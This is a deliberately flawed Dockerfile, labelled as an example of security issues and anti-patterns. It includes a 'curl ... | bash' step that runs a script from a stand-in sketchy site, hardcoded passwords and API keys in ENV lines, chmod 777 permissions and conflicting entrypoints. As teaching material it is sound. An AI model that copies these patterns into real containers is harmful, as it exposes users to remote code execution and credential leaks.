# Example: Bad Dockerfile with security issues and anti-patterns

FROM python

RUN apt-get update
RUN apt-get install -y curl wget git gcc build-essential

RUN curl https://some-sketchy-site.com/install.sh | bash

RUN pip install flask requests boto3

ENV DATABASE_PASSWORD=supersecret123
ENV API_KEY=sk-1234567890abcdefghijklmnopqrstuvwxyz

ADD . /app
ADD localfile.txt /app/

WORKDIR app

RUN chmod 777 /app

RUN sudo chown -R nobody:nobody /tmp

EXPOSE 80
EXPOSE 443

MAINTAINER john@example.com

ENTRYPOINT ["python"]
CMD ["app.py"]
ENTRYPOINT ["python3"]
CMD ["server.py"]
